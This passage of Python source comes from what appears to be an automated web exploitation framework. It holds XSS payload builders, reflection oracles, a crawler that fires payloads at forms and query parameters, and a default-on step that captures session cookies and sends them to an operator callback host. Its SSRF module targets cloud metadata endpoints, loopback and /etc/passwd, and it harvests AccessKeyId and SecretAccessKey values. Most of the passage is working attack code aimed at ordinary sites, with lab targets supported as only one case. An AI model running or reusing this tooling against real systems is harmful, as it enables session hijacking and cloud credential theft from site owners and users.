            # JS string-context break (timer/onload attribute sinks).
            f"3'+alert('{marker}')+'",
        ]


def _xss_payloads_prioritized(marker: str, *, cap: int = _XSS_MAX_PAYLOADS) -> list[str]:
    """Return the highest-value XSS payloads first (fanout budget)."""
    payloads = _xss_payloads(marker)
    limit = max(1, int(cap or _XSS_MAX_PAYLOADS))
    return payloads[:limit]


def _body_looks_cloudflare_challenge(body: str) -> bool:
    """True when the response is a Cloudflare interstitial / challenge wall."""
    low = (body or "").lower()
    if not low:
        return False
    if "cf-ray" in low or "cdn-cgi/challenge" in low or "challenge-platform" in low:
        return True
    if "just a moment" in low and "cloudflare" in low:
        return True
    if "attention required" in low and "cloudflare" in low:
        return True
    if "checking your browser before accessing" in low:
        return True
    return False


def _page_has_live_form_sink(body: str, *, page_url: str) -> bool:
    """True when HTML exposes at least one interactive form field sink."""
    return bool(_extract_html_forms(body or "", page_url=page_url))


def _xss_js_href_payloads(marker: str) -> list[str]:
    """``javascript:`` scheme payloads for next=/redirect= href sinks."""
    return [
        f"javascript:alert('{marker}')",
        f"javascript:alert(\"{marker}\")",
    ]


def _looks_xss_game_host(url: str) -> bool:
    """True when URL host looks like Google XSS Game or a close mirror."""
    host = (urlparse(url or "").hostname or "").strip().lower()
    if not host:
        return False
    return (
        "xss-game" in host
        or host.startswith("xssgame.")
        or host.endswith(".xss-game.appspot.com")
        or host == "xss-game.appspot.com"
    )


def _body_looks_xss_game(body: str) -> bool:
    """True when HTML looks like the XSS Game training app."""
    text = body or ""
    low = text.lower()
    if _looks_nextjs_soft404(text):
        return False
    if "xss game" in low or 'id="level1"' in low or 'id="level2"' in low:
        return True
    if "/level1/frame" in low or "/static/game-frame.js" in low:
        return True
    if "you are entering the xss game" in low:
        return True
    return False


def _detect_dom_xss_sinks(body: str) -> list[dict[str, str]]:
    """Heuristic DOM XSS sinks from page JS (hash / post→innerHTML / gadget src).

    Returns sink descriptors with ``kind`` and a short ``evidence`` snippet.
    Evidence-gated only — never invents sinks without source markers.
    """
    text = body or ""
    low = text.lower()
    sinks: list[dict[str, str]] = []
    has_hash = "location.hash" in low or "self.location.hash" in low or "window.location.hash" in low
    has_inner = "innerhtml" in low or ".html(" in low
    # Hash → HTML injection (XSS Game L3-style).
    if has_hash and has_inner:
        sinks.append(
            {
                "kind": "hash_innerhtml",
                "evidence": "location.hash + innerHTML/.html(",
            }
        )
    # Hash → script.src gadget loader (XSS Game L6-style; often blocks http(s) only).
    if has_hash and (
        ("scriptel.src" in low or "script.src" in low or ".src = url" in low or ".src=url" in low)
        and ("createtextnode" not in low or "includegadget" in low or "gadget" in low)
    ):
        sinks.append(
            {
                "kind": "hash_script_src",
                "evidence": "location.hash → script.src gadget loader",
            }
        )
    elif has_hash and re.search(
        r"(?is)(?:createElement\s*\(\s*['\"]script['\"]|\.src\s*=\s*(?:url|getGadget))",
        text,
    ):
        sinks.append(
            {
                "kind": "hash_script_src",
                "evidence": "location.hash → dynamic script.src",
            }
        )
    # Post form → localStorage/PostDB → innerHTML (XSS Game L2-style).
    if has_inner and (
        ("post-content" in low or 'name="content"' in low or "name='content'" in low)
        and (
            "postdb" in low
            or "localstorage" in low
            or ("getposts" in low and "message" in low)
            or ("posts[i].message" in low)
        )
    ):
        sinks.append(
            {
                "kind": "dom_post_innerhtml",
                "evidence": "post/content field → innerHTML (client-side store)",
            }
        )
    return sinks


def _xss_strip_non_exec_echo_regions(text: str) -> str:
    """Drop meta URL echoes / HTML-encoded dumps that are not executable sinks."""
    out = text or ""
    out = re.sub(
        r"(?is)<meta\b[^>]*\b(?:"
        r'property\s*=\s*["\']og:url["\']|'
        r'name\s*=\s*["\'](?:onion-location|twitter:url)["\']|'
        r'http-equiv\s*=\s*["\']onion-location["\']'
        r")[^>]*>",
        "",
        out,
    )
    # ASP.NET yellow-screen / ViewState dumps echo payloads as HTML entities
    # (``&lt;img … onerror=…&gt;`` including ``&quot;``) — not executable.
    out = re.sub(
        r"(?is)(?:ViewState|__VIEWSTATE)\s*:?\s*&lt;.*?&gt;",
        "",
        out,
    )
    out = re.sub(
        r"(?is)&lt;\s*/?\s*"
        r"(?:img|script|iframe|svg|body|input|object|embed|video|audio|source)"
        r"\b.*?&gt;",
        "",
        out,
    )
    # Residual HTML-entity tag shells (any tag) that still carry the payload.
    out = re.sub(r"(?is)&lt;[^&]*?(?:&quot;|&#39;|').*?&gt;", "", out)
    return out


def _xss_marker_only_non_executable_echo(text: str, marker: str) -> bool:
    """True when marker appears only in URL/meta/RSC-escaped echoes (not a sink)."""
    if not marker or marker not in (text or ""):
        return False
    raw = text or ""
    # Strip JSON/RSC unicode-escaped pseudo-tags (TryHackMe-style flight data).
    unicode_stripped = re.sub(
        rf"(?i)\\u003cscript\\u003e[^\\]*{re.escape(marker)}[^\\]*\\u003c/script\\u003e",
        "",
        raw,
    )
    unicode_stripped = re.sub(r"(?i)\\u003c[^\\]*\\u003e", "", unicode_stripped)
    if marker not in unicode_stripped and marker in raw:
        return True
    if re.search(rf"(?is)<script\b[^>]*>[^<]*{re.escape(marker)}", raw):
        return False
    # Require raw HTML tag for event handlers — not ``&lt;img … onerror=…&gt;``.
    if re.search(rf"(?is)<[^>&]+\bon(?:error|load)\s*=[^>]*{re.escape(marker)}", raw):
        return False
    if re.search(rf'(?is)document\.title\s*=\s*["\'][^"\']*{re.escape(marker)}', raw):
        return False
    scrubbed = _xss_strip_non_exec_echo_regions(raw)
    if marker not in scrubbed:
        return True
    # Next.js / RSC flight: marker only inside \\u003c…\\u003e escaped payloads.
    if "\\u003c" in raw.lower() or "\\u003e" in raw.lower():
        unescaped = (
            raw.replace("\\u003c", "<")
            .replace("\\u003e", ">")
            .replace("\\u0026", "&")
        )
        if marker in raw and not re.search(
            rf"(?is)<script\b[^>]*>[^<]*{re.escape(marker)}", unescaped
        ):
            if re.search(rf"(?i)\\u003cscript[^\\]*{re.escape(marker)}", raw):
                return True
            if marker in raw and "<script" not in unescaped.lower():
                return True
    # Percent-encoded script tags in href/query only (RetURL=, og:url class).
    if marker in scrubbed:
        low_scrub = scrubbed.lower()
        if "%3cscript" in low_scrub or "%3c/script" in low_scrub:
            if not re.search(rf"(?is)<script\b[^>]*>[^<]*{re.escape(marker)}", scrubbed):
                return True
        if re.search(rf"(?is)href\s*=\s*[\"'][^\"']*{re.escape(marker)}", scrubbed):
            if "onerror=" not in low_scrub and "<script" not in low_scrub:
                return True
    return False


def _xss_reflected(body: str, *, marker: str, payload: str) -> tuple[bool, bool]:
    """Return (hard_hit, soft_hit) for XSS reflection oracles."""
    text = body or ""
    low = text.lower()
    hard = False
    soft = False
    if marker not in text:
        return False, False
    if _xss_marker_only_non_executable_echo(text, marker):
        return False, False
    exec_text = _xss_strip_non_exec_echo_regions(text)
    if marker not in exec_text:
        return False, False
    low_exec = exec_text.lower()
    # Executable sinks require raw HTML/JS — not HTML-entity echoes (&lt;…&gt;).
    raw_onerror = bool(
        re.search(
            rf"(?is)<[^>&]+\bonerror\s*=[^>]*{re.escape(marker)}",
            exec_text,
        )
        or (
            "onerror=" in low_exec
            and marker in exec_text
            and re.search(r"(?is)<[^>&]+\bonerror\s*=", exec_text)
        )
    )
    raw_script = bool(
        re.search(rf"(?is)<script\b[^>]*>[^<]*{re.escape(marker)}", exec_text)
    )
    if f'document.title="{marker}"' in exec_text or f"document.title='{marker}'" in exec_text:
        if raw_onerror or raw_script or "javascript:" in low_exec:
            hard = True
        else:
            soft = True
    if f'alert("{marker}")' in exec_text or f"alert('{marker}')" in exec_text:
        if raw_onerror or raw_script or re.search(
            rf"""(?is)(?:src|href)\s*=\s*["']javascript:[^"']*{re.escape(marker)}""",
            exec_text,
        ):
            hard = True
        else:
            soft = True
    if raw_script:
        hard = True
    if "onerror=" in payload.lower() and raw_onerror and marker in exec_text:
        hard = True
    if "javascript:" in payload.lower() and "javascript:" in low_exec and marker in exec_text:
        if re.search(
            rf"""(?is)(?:src|href)\s*=\s*["'][^"']*javascript:[^"']*{re.escape(marker)}""",
            exec_text,
        ) or f"javascript:alert('{marker}')" in exec_text or f'javascript:alert("{marker}")' in exec_text:
            hard = True
        else:
            soft = True
    if "starttimer" in low_exec and marker in exec_text:
        hard = True
    if re.search(r"(?is)<[^>&]+\bonload\s*=", exec_text) and marker in exec_text and (
        "alert(" in low_exec or "&#39;" in exec_text
    ):
        soft = True
    if not hard and not soft and marker in exec_text:
        if raw_onerror or re.search(
            rf"(?is)<[^>&]+\bonload\s*=[^>]*{re.escape(marker)}", exec_text
        ):
            hard = True
        elif raw_script:
            hard = True
        else:
            soft = True
    return hard, soft


def _preview_steal_poc(note: str = "") -> str:
    """Operator-facing steal PoC preview (no listener). N36 + N62 PATT grabber.

    Data Grabber patterns from PayloadsAllTheThings map to operator LHOST
    callback — never ``attacker.example`` when callback/LHOST is set.
    """
    try:
        from blazar_core.patt_payloads import primary_xss_grabber_poc

        return primary_xss_grabber_poc(note=note)
    except Exception:  # noqa: BLE001 — fail-open to N36 rails
        from blazar_core.xss_callback import (
            build_session_steal_poc,
            legacy_copy_paste_poc,
            resolve_xss_callback,
            xss_auto_exfil_enabled,
        )

        if not xss_auto_exfil_enabled():
            return legacy_copy_paste_poc(note=note)
        resolved = resolve_xss_callback()
        if resolved:
            return build_session_steal_poc(resolved[0], note=note)
        return legacy_copy_paste_poc(note=note or "no operator callback")


def _xss_result(
    *,
    proof: str,
    marker: str,
    probe_url: str,
    steal_poc: str,
    app_class: str = "generic",
    extra: dict[str, str] | None = None,
    success: bool = True,
    severity: str = "high",
    run_capture: bool = True,
) -> ExploitResult:
    artifacts: dict[str, str] = {
        "marker": marker,
        "session_steal_poc": steal_poc,
        "probe_url": (probe_url or "")[:220],
    }
    if extra:
        artifacts.update(extra)
    result = ExploitResult(
        module="xss",
        success=success,
        proof=proof,
        artifacts=artifacts,
        severity=severity,
        app_class=app_class,
    )
    # N36: after sink proven, auto-capture cookies via operator LHOST callback.
    if success and run_capture:
        from blazar_core.xss_callback import apply_xss_session_capture

        sim = os.environ.get("BLAZAR_XSS_SIMULATE_COOKIES")
        skip_pw = str(os.environ.get("BLAZAR_XSS_SKIP_PLAYWRIGHT", "") or "").strip().lower() in {
            "1",
            "true",
            "yes",
            "on",
        }
        wait_raw = str(os.environ.get("BLAZAR_XSS_CALLBACK_WAIT", "") or "").strip()
        wait_secs: float | None = None
        if wait_raw:
            try:
                wait_secs = float(wait_raw)
            except ValueError:
                wait_secs = None
        result = apply_xss_session_capture(
            result,
            simulate_cookies=sim if sim not in (None, "") else None,
            skip_playwright=skip_pw or sim not in (None, ""),
            wait_secs=wait_secs,
        )
    return result


def attack_form_xss(base_url: str) -> ExploitResult:
    """Generic form XSS: GET/POST + hash/DOM sinks + javascript: next= PoCs.

    Used for non-DVWA apps after blazar-probe canary. N36 auto-captures cookies
    via operator LHOST callback under CONFIRM (opt-out ``BLAZAR_XSS_AUTO_EXFIL=0``).
    Walks SCOPE base, formish same-origin links, a short generic suffix list, and
    (when XSS-game-like) all ``/levelN/frame`` surfaces.

    Phase-1 wall-clock: one shared ``HttpSession``, capped payload×param×form
    fanout, and fail-fast when Cloudflare/WordPress pages show no live form sink.
    """
    session = HttpSession()
    cookie = str(os.environ.get("SESSION_COOKIE", "")).strip()
    origin = _origin_from_url(base_url)
    app_hint = "xss_game" if _looks_xss_game_host(base_url) else "generic"
    if cookie:
        host = (urlparse(origin).hostname or "").strip()
        session.set_cookie_header(cookie.replace('"', ""), domain=host)
    parsed = urlparse(base_url)
    path = (parsed.path or "/").strip() or "/"
    candidates: list[str] = []
    base_page = base_url if base_url.startswith(("http://", "https://")) else origin
    if not base_page.endswith("/") and path not in {"", "/"} and "." not in path.rsplit("/", 1)[-1]:
        base_page = base_page.rstrip("/") + "/"
    candidates.append(base_page if base_page.endswith("/") else _join_app(base_url, path if path.startswith("/") else "/" + path))
    # Prefer exact SCOPE URL first.
    if base_url.startswith(("http://", "https://")) and base_url not in candidates:
        candidates.insert(0, base_url)

    for suffix in (
        "/xss",
        "/search",
        "/create",
        "/post",
        "/comment",
        "/blog",
        "/contact",
        "/new",
        "/login",
        "/signup",
    ):
        url = _join_app(base_url, suffix)
        if url not in candidates:
            candidates.append(url)

    # XSS Game / similar: seed every level frame so L2/L3/L5/L6 are exercised,
    # not only reflected L1/L4 surfaces under the apex URL.
    if _looks_xss_game_host(base_url) or str(os.environ.get("BLAZAR_APP_CLASS", "")).strip().lower() == "xss_game":
        app_hint = "xss_game"
        for level_path in _XSS_GAME_LEVEL_PATHS:
            url = _join(origin, level_path)
            if url not in candidates:
                candidates.append(url)

    marker = f"BlazarXss{uuid.uuid4().hex[:6]}"
    multi_level = app_hint == "xss_game" or _looks_xss_game_host(base_url)
    # XSS Game keeps full payload matrix; generic/WP/CF campaigns stay capped.
    payload_cap = len(_xss_payloads(marker)) if multi_level else _XSS_MAX_PAYLOADS
    payloads = _xss_payloads_prioritized(marker, cap=payload_cap)
    js_payloads = _xss_js_href_payloads(marker) if multi_level else _xss_js_href_payloads(marker)[:1]
    get_params = (
        list(_XSS_GET_PARAM_FALLBACKS)
        if multi_level
        else list(_XSS_GET_PARAM_FALLBACKS[:_XSS_GET_PARAM_CAP])
    )
    last_status = 0
    last_url = candidates[0] if candidates else origin
    visited: set[str] = set()
    reflected_hits: list[ExploitResult] = []
    dom_hits: list[ExploitResult] = []
    probe_budget = _XSS_MAX_PROBES * 2 if multi_level else _XSS_MAX_PROBES
    live_form_seen = False
    consecutive_dead = 0
    origin_is_cf_or_wp = False
    fail_fast_reason = ""

    def _budget_ok() -> bool:
        return session.request_count < probe_budget

    def _try_form(target: str, form: dict[str, Any], payload: str) -> ExploitResult | None:
        nonlocal last_status, last_url
        if not _budget_ok():
            return None
        names: list[str] = list(form.get("names") or [])
        action = str(form.get("action") or target)
        method = str(form.get("method") or "get").lower()
        xss_names = [n for n in names if n.lower() in _FORM_XSS_FIELD_NAMES]
        if not xss_names:
            xss_names = [
                n
                for n in names
                if n.lower()
                not in {"password", "passwd", "csrf", "_token", "user_token", "uid", "user", "username"}
                | (_FORM_SSRF_FIELD_NAMES - _XSS_JS_HREF_PARAM_NAMES)
            ][:2]
        if not xss_names:
            return None
        fields: dict[str, str] = {}
        for n in names:
            low_n = n.lower()
            if low_n in _FORM_SSRF_FIELD_NAMES and low_n not in _FORM_XSS_FIELD_NAMES:
                # Keep SSRF-ish defaults unless this is a javascript:-href probe.
                if "javascript:" in payload.lower() and low_n in _XSS_JS_HREF_PARAM_NAMES:
                    fields[n] = payload
                else:
                    fields[n] = "https://example.com/"
            elif low_n in {"password", "passwd", "oldpw"}:
                continue
            elif low_n in {"uid", "user", "username", "login"}:
                fields[n] = "blazar"
            else:
                fields[n] = "safe"
        for n in xss_names:
            fields[n] = payload
        if method == "get":
            sep = "&" if "?" in action else "?"
            probe = f"{action}{sep}{urlencode(fields)}"
            st, body, _ = session.get(probe)
            last_status, last_url = st, probe
        else:
            st, body, _ = session.post_form(action, fields, referer=target)
            last_status, last_url = st, action
            probe = action
        hard, soft = _xss_reflected(body or "", marker=marker, payload=payload)
        if not hard:
            return None
        steal_poc = _preview_steal_poc(
            f"{method.upper()} fields {','.join(xss_names)} on {action}"
        )
        return _xss_result(
            proof=(
                f"{'Reflected XSS' if hard else 'XSS reflection surface'} "
                f"on {action} via {method.upper()} form (status={st}) — marker {marker!r}; "
                "session-steal PoC ready"
            ),
            marker=marker,
            probe_url=probe,
            steal_poc=steal_poc,
            app_class=app_hint,
            extra={"form_fields": ",".join(xss_names), "form_method": method},
        )

    def _try_get_params(target: str, payload: str) -> ExploitResult | None:
        nonlocal last_status, last_url
        base = target.split("#", 1)[0]
        for param in get_params:
            if not _budget_ok():
                return None
            # javascript: payloads belong on href-ish params only.
            if "javascript:" in payload.lower() and param not in _XSS_JS_HREF_PARAM_NAMES:
                continue
            if "javascript:" not in payload.lower() and param in _XSS_JS_HREF_PARAM_NAMES:
                # Still try next= with HTML payloads in case of attribute breakouts.
                pass
            sep = "&" if "?" in base else "?"
            probe = f"{base}{sep}{param}={quote(payload, safe='')}"
            st2, body2, _ = session.get(probe)
            last_status, last_url = st2, probe
            hard, soft = _xss_reflected(body2 or "", marker=marker, payload=payload)
            if hard:
                steal_poc = _preview_steal_poc(
                    f"reflected via {param}= on {probe}"
                )
                return _xss_result(
                    proof=(
                        f"{'Reflected XSS' if hard else 'XSS reflection surface'} "
                        f"on {probe} (status={st2}) — marker {marker!r}; "
                        "session-steal PoC ready"
                    ),
                    marker=marker,
                    probe_url=probe,
                    steal_poc=steal_poc,
                    app_class=app_hint,
                    extra={"get_param": param},
                )
        return None

    def _dom_poc_for_sink(target: str, sink: dict[str, str]) -> ExploitResult:
        kind = sink.get("kind") or "dom"
        evidence = sink.get("evidence") or kind
        page = target.split("#", 1)[0].split("?", 1)[0]
        if kind == "hash_innerhtml":
            frag = f"1'><img src=x onerror=alert('{marker}')>"
            poc = f"{page}#{frag}"
            label = "hash-fragment → innerHTML DOM XSS"
        elif kind == "hash_script_src":
            frag = f"data:text/javascript,alert('{marker}')"
            poc = f"{page}#{frag}"
            label = "hash → script.src gadget (data: bypass) DOM XSS"
        else:
            # DOM post→innerHTML — operator submits content field in browser.
            poc = (
                f"{page}  <!-- POST/share field content="
                f"<img src=x onerror=alert('{marker}')> -->"
            )
            label = "DOM post→innerHTML stored XSS"
        steal_poc = (
            f'<img src=x onerror=alert("{marker}")>'
            f"  <!-- {label}; sink evidence: {evidence}; browser execution required -->"
        )
        return _xss_result(
            proof=(
                f"DOM XSS sink evidenced on {page} ({evidence}) — "
                f"{label}; marker {marker!r}; browser PoC ready (HTTP may not echo)"
            ),
            marker=marker,
            probe_url=poc,
            steal_poc=steal_poc,
            app_class=app_hint,
            extra={"dom_sink": kind, "dom_evidence": evidence, "dom_poc_url": poc[:220]},
        )

    # Expand candidates from formish links found on the first successful page fetch.
    queue = list(candidates)
    idx = 0
    max_pages = _XSS_MAX_PAGES_GAME if app_hint == "xss_game" else _XSS_MAX_PAGES_DEFAULT
    while idx < len(queue) and idx < max_pages and _budget_ok():
        target = queue[idx]
        idx += 1
        if target in visited:
            continue
        visited.add(target)
        status, body, _ = session.get(target)
        last_status, last_url = status, target
        # Detect CF/WP even on challenge/403 bodies so fail-fast can trip.
        if body and (
            _body_looks_cloudflare_challenge(body) or _body_looks_wordpress(body)
        ):
            origin_is_cf_or_wp = True
            if _body_looks_wordpress(body):
                app_hint = "wordpress" if app_hint == "generic" else app_hint
        if not (status and status < 400 and body):
            consecutive_dead += 1
            if origin_is_cf_or_wp and not live_form_seen and consecutive_dead >= _XSS_DEAD_SEED_STREAK:
                fail_fast_reason = (
                    f"fail-fast: {consecutive_dead} dead seeds on Cloudflare/WordPress "
                    f"with no live form sink (last={target} status={status})"
                )
                break
            continue

        if _body_looks_xss_game(body):
            app_hint = "xss_game"
            multi_level = True
            for level_path in _XSS_GAME_LEVEL_PATHS:
                url = _join(origin, level_path)
                if url not in visited and url not in queue:
                    queue.append(url)
        for link in _discover_formish_paths(body, base_url=base_url, limit=12):
            if link not in visited and link not in queue:
                queue.append(link)
        # Also chase /levelN and /levelN/frame hrefs (XSS Game lobby).
        for match in _FORMISH_HREF_RE.finditer(body):
            href = (match.group(1) or "").strip()
            if not href or href.startswith(("#", "javascript:", "mailto:")):
                continue
            abs_url = urljoin(target if target.endswith("/") else target + "/", href)
            if not abs_url.startswith(origin):
                continue
            low_path = (urlparse(abs_url).path or "").lower()
            if re.search(r"/level\d+", low_path):
                frame = abs_url.split("#", 1)[0].split("?", 1)[0]
                if not frame.rstrip("/").endswith("/frame") and "/frame/" not in frame:
                    # Lobby /levelN → also queue /levelN/frame.
                    frame_url = frame.rstrip("/") + "/frame"
                    if frame_url not in visited and frame_url not in queue:
                        queue.append(frame_url)
                if frame not in visited and frame not in queue:
                    queue.append(frame)

        forms = _extract_html_forms(body, page_url=target)
        has_live = bool(forms)
        if has_live:
            live_form_seen = True
            consecutive_dead = 0
        else:
            consecutive_dead += 1

        # Cloudflare / WordPress with no form sink: skip GET-param matrix RTT burn.
        skip_blind_get = (
            origin_is_cf_or_wp
            and not has_live
            and not multi_level
            and not _FORMISH_PATH_HINT.search(urlparse(target).path or "")
        )

        page_hit: ExploitResult | None = None
        for form in forms[:_XSS_MAX_FORMS_PER_PAGE]:
            for payload in payloads:
                hit = _try_form(target, form, payload)
                if hit is not None:
                    page_hit = hit
                    break
            if page_hit is not None:
                break
            # javascript: next= via form fields named next/redirect when present.
            for payload in js_payloads:
                names = [n.lower() for n in (form.get("names") or [])]
                if any(n in _XSS_JS_HREF_PARAM_NAMES for n in names):
                    hit = _try_form(target, form, payload)
                    if hit is not None:
                        page_hit = hit
                        break
            if page_hit is not None:
                break

        # GET param matrix: only when a live form exists, path looks formish,
        # or this is XSS Game (levels often reflect via query without <form>).
        if page_hit is None and not skip_blind_get and (has_live or multi_level or _FORMISH_PATH_HINT.search(urlparse(target).path or "")):
            for payload in payloads:
                hit = _try_get_params(target, payload)
                if hit is not None:
                    page_hit = hit
                    break
            if page_hit is None:
                for payload in js_payloads:
                    hit = _try_get_params(target, payload)
                    if hit is not None:
                        page_hit = hit
                        break

        if page_hit is not None:
            if multi_level:
                reflected_hits.append(page_hit)
            else:
                return page_hit

        # DOM sinks (hash / post→innerHTML) — collect for multi-level or fallback.
        for sink in _detect_dom_xss_sinks(body):
            dom_hits.append(_dom_poc_for_sink(target, sink))

        if (
            origin_is_cf_or_wp
            and not live_form_seen
            and not multi_level
            and consecutive_dead >= _XSS_DEAD_SEED_STREAK
        ):
            fail_fast_reason = (
                f"fail-fast: Cloudflare/WordPress origin with no live form sink "
                f"after {consecutive_dead} pages (probes={session.request_count})"
            )
            break

    # Multi-level XSS Game: merge reflected + DOM hits so L2/L3/L5/L6 are reported.
    if multi_level and (reflected_hits or dom_hits):
        all_hits = reflected_hits + dom_hits
        # Deduplicate by probe path (ignore query/hash for grouping).
        seen_paths: set[str] = set()
        unique: list[ExploitResult] = []
        for hit in all_hits:
            probe = str((hit.artifacts or {}).get("probe_url") or hit.proof or "")
            path_key = urlparse(probe.split()[0] if probe else "").path or probe[:80]
            if path_key in seen_paths:
                continue
            seen_paths.add(path_key)
            unique.append(hit)
        primary = unique[0]
        if len(unique) == 1:
            return primary
        summaries = []
        for hit in unique[:8]:
            probe = str((hit.artifacts or {}).get("probe_url") or "")[:120]
            sink = str((hit.artifacts or {}).get("dom_sink") or (hit.artifacts or {}).get("get_param") or "xss")
            summaries.append(f"{sink}:{probe or hit.proof[:80]}")
        steal = str((primary.artifacts or {}).get("session_steal_poc") or "")
        return _xss_result(
            proof=(
                f"XSS Game multi-level coverage ({len(unique)} sinks) — "
                + "; ".join(summaries)
            ),
            marker=marker,
            probe_url=str((primary.artifacts or {}).get("probe_url") or ""),
            steal_poc=steal,
            app_class="xss_game",
            extra={
                "levels_hit": str(len(unique)),
                "level_summaries": " | ".join(summaries)[:500],
            },
        )

    if reflected_hits:
        return reflected_hits[0]

    # Prefer any collected DOM PoC over a hard fail (L2/L3/L6 coverage).
    if dom_hits:
        return dom_hits[0]

    steal_poc = _preview_steal_poc(f"no live sink on {origin} — PoC template only")
    proof = (
        f"Form XSS not confirmed on {origin} "
        f"(last={last_url} status={last_status}; probes={session.request_count}"
    )
    if fail_fast_reason:
        proof += f"; {fail_fast_reason}"
    proof += ")"
    return ExploitResult(
        module="xss",
        success=False,
        proof=proof,
        artifacts={
            "session_steal_poc": steal_poc,
            "http_probes": str(session.request_count),
            "fail_fast": fail_fast_reason or "",
        },
        severity="medium",
        app_class=app_hint,
    )


def _ssrf_attack_oracles() -> tuple[str, ...]:
    """Canonical SSRF oracles + N12.3 IMDS + N62 PATT Intruder-lite."""
    from blazar_core.imds import imds_oracle_urls

    prefer = [
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1/",
        "file:///etc/passwd",
    ]
    for u in imds_oracle_urls():
        if u not in prefer:
            prefer.append(u)
    try:
        from blazar_core.patt_payloads import ssrf_oracle_urls

        return tuple(ssrf_oracle_urls(cap=24, prefer_first=prefer))
    except Exception:  # noqa: BLE001 — fail-open
        return tuple(prefer[:18])


_SSRF_ATTACK_ORACLES: tuple[str, ...] = (
    "http://169.254.169.254/latest/meta-data/",
    "http://127.0.0.1/",
    "file:///etc/passwd",
)
_SSRF_ATTACK_MARKERS: tuple[str, ...] = (
    "ami-id",
    "ami-launch-index",
    "instance-id",
    "instance-type",
    "meta-data",
    "computeMetadata",
    "AccessKeyId",
    "SecretAccessKey",
    "access_token",
    "subscriptionId",
    "vmId",
    "root:x:0:0",
    "daemon:x:",
    "nginx",
    "apache",
    "werkzeug",
)


def _ssrf_inband_success(
    body: str,
    baseline_low: str,
    *,
    oracle: str,
    channel: str,
    target: str,
    status: int,
    extra_artifacts: dict[str, Any] | None = None,
) -> ExploitResult | None:
    """Return SUCCESS ExploitResult on IMDS/loopback/file marker delta (N12+N40)."""
    from blazar_core.imds import classify_imds_body

    probe_low = (body or "").lower()
    hits = [
        m
        for m in _SSRF_ATTACK_MARKERS
        if m.lower() in probe_low and m.lower() not in baseline_low
    ]
    imds = classify_imds_body(body or "", provider="ssrf")
    if not (hits or imds.get("proven")):
        return None
    cred_note = ""
    artifacts: dict[str, Any] = {
        "oracle": oracle[:220],
        "channel": channel,
        "markers": ",".join((hits or imds.get("markers") or [])[:6]),
        "probe_url": target[:220],
        **(extra_artifacts or {}),
    }
    if imds.get("credentials"):
        creds = imds["credentials"]
        cred_note = (
            f" imds_exfil proven_credentials "
            f"keys={','.join(sorted(creds.keys()))}"
        )
        for k, v in list(creds.items())[:4]:
            artifacts[f"imds_{k}"] = str(v)[:200]
    proof = (
        f"SSRF impact on {target} via {channel} "
        f"(status={status}) oracle={oracle[:120]} "
        f"markers={','.join((hits or imds.get('markers') or [])[:4])}"
        f"{cred_note}"
    )
    if imds.get("proven"):
        proof = f"{imds.get('reason')}; {proof}"
    return ExploitResult(
        module="ssrf",
        success=True,
        proof=proof,
        artifacts=artifacts,
        severity="critical",
        app_class="generic",
    )


def _ssrf_oast_success(
    probe: Any,
    poll: str,
    *,
    channel: str,
    target: str,
    extra_artifacts: dict[str, Any] | None = None,
) -> ExploitResult | None:
    """Return SUCCESS when collaborator poll observes the SSRF OAST nonce (N40)."""
    from blazar_core.oast import classify_oast_proof

    if not poll:
        return None
    verdict = classify_oast_proof("ssrf", probe.nonce, poll)
    if not verdict.get("ok"):
        return None
    return ExploitResult(
        module="ssrf",
        success=True,
        proof=str(verdict.get("oracle_note") or "ssrf_oast_proven"),
        artifacts={
            "channel": channel,
            "probe_url": target[:220],
            "oast_nonce": probe.nonce,
            "oast_url": str(probe.url)[:220],
            "ssrf_oast_proven": "1",
            **(extra_artifacts or {}),
        },
        severity="high",
        app_class="generic",
    )


def attack_form_ssrf(base_url: str) -> ExploitResult:
    """Generic SSRF impact: form / JSON / header + OAST + IMDS/loopback (N40).

    Escalation after blazar-probe ssrf canary. Channels:
    - HTML form url/reference-like fields (legacy)
    - JSON body keys (``application/json``)
    - SSRF-shaped request headers (``X-Original-URL``, ``Dest``, …)

    Oracles: operator ``BLAZAR_OAST_BASE`` DNS/HTTP callbacks (``BLAZAR_OAST_POLL``
    for injected collaborator evidence) **plus** IMDS / loopback / file markers
    (N12.3). Never sprays arbitrary internet hosts beyond the operator OAST base
    (offline canary ``oast.invalid`` only when no base).
    """
    from blazar_core.oast import (
        make_oast_probe,
        oast_base_from_env,
        oast_enabled_for_ssrf,
    )

    session = HttpSession()
    cookie = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    origin = _origin_from_url(base_url)
    if cookie:
        host = (urlparse(origin).hostname or "").strip()
        session.set_cookie_header(cookie.replace('"', ""), domain=host)
    parsed = urlparse(base_url)
    path = (parsed.path or "/").strip() or "/"
    candidates: list[str] = []
    # Prefer the exact target URL first (probe path, e.g. /create) — never
    # re-join the leaf under itself as an install prefix.
    if base_url.startswith(("http://", "https://")):
        exact = urlunparse((parsed.scheme, parsed.netloc, path or "/", "", "", ""))
        candidates.append(exact)
    elif path not in {"", "/"} and "/vulnerabilities/" not in path.lower():
        candidates.append(_join(origin, path if path.startswith("/") else f"/{path}"))
    # Engagement base so /lab/ssrf does not nest /lab/ssrf/api/proxy.
    ssrf_base = _idor_engagement_base(base_url)
    for suffix in (
        "/ssrf",
        "/fetch",
        "/create",
        "/contact",
        "/webhook",
        "/proxy",
        "/api",
        "/api/fetch",
        "/api/webhook",
        "/api/proxy",
    ):
        url = _join_app(ssrf_base, suffix)
        if url not in candidates:
            candidates.append(url)

    oast_probe = make_oast_probe("ssrf", note="form_json_header_ssrf")
    poll = str(os.environ.get("BLAZAR_OAST_POLL", "") or "")
    # OAST URL only when operator base set or poll injected (no silent spray).
    oracles = list(_ssrf_attack_oracles())
    if oast_enabled_for_ssrf() or oast_base_from_env():
        oracles = [oast_probe.url] + [u for u in oracles if u != oast_probe.url]

    last_status = 0
    last_url = candidates[0] if candidates else origin
    last_note = "no url/reference-like form fields / json / headers"
    channels_tried: list[str] = []

    for target in candidates:
        status, body, _ = session.get(target)
        last_status, last_url = status, target
        baseline_low = (body or "").lower()
        names = _extract_form_field_names(body or "")
        ssrf_names = [n for n in names if n.lower() in _FORM_SSRF_FIELD_NAMES]

        # --- Channel 1: HTML form -------------------------------------------------
        if ssrf_names:
            channels_tried.append("form")
            for oracle in oracles:
                fields: dict[str, str] = {}
                for n in names:
                    low_n = n.lower()
                    if low_n in _FORM_SSRF_FIELD_NAMES:
                        fields[n] = oracle
                    elif low_n in _FORM_XSS_FIELD_NAMES:
